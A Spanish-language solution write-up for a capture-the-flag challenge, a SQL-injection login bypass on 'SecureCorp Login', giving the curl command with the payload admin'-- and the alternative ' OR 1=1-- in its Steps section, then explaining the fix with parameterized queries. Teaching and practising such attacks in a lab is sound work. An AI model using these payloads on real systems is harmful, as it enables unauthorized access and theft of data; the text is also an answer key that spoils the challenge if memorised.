# Solución: SQL Injection: SecureCorp Login

## Vulnerabilidad

Inyección SQL (CWE-89). El login construye la consulta concatenando la entrada:

```sql
SELECT * FROM users WHERE username='<usuario>' AND password='<contraseña>'
```

Una comilla en el usuario cierra la cadena y el resto de la entrada pasa a ser SQL. Si el usuario
resultante es `admin`, la aplicación lee la tabla `secrets` y muestra su contenido.

## Herramientas

Navegador o `curl` (sqlmap también lo detecta, pero no hace falta).

## Pasos

1. Escribe `'` como usuario: la consulta se rompe y el login falla de forma distinta.
2. Entra como administrador comentando la comprobación de la contraseña:

   ```bash
   curl -X POST http://<IP>/ --data-urlencode "username=admin'--" --data-urlencode 'password=x'
   ```

   La consulta queda `... WHERE username='admin'--' AND password='x'` y todo lo que sigue a `--` es un
   comentario. (`' OR 1=1--` también sirve: devuelve la primera fila, que es la del administrador.)
3. La página responde "Welcome admin! Secret:" seguido de la flag.

## La flag

Cambia en cada instancia: tiene la forma `CTF{..._<16 caracteres hexadecimales>}`.

## Cómo se corrige

Consultas parametrizadas (`c.execute("... WHERE username=? AND password=?", (u, p))`) y contraseñas
guardadas con un hash, nunca en claro.
